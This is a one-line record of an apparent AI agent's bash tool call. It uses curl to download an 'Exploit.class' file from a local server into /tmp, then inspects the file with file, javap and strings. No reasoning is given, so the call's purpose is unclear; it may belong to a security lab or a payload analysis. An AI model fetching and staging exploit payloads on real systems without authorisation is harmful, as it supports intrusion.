# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"curl -s http://127.0.0.1:9090/Exploit.class -o /tmp/Exploit.class \u0026\u0026 file /tmp/Exploit.class \u0026\u0026 ls -la /tmp/Exploit.class \u0026\u0026 (javap -c -p /tmp/Exploit.class 2\u003e/dev/null || strings /tmp/Exploit.class | head -50)","timeout":30},"identifier":"download_exploit_class"}
```

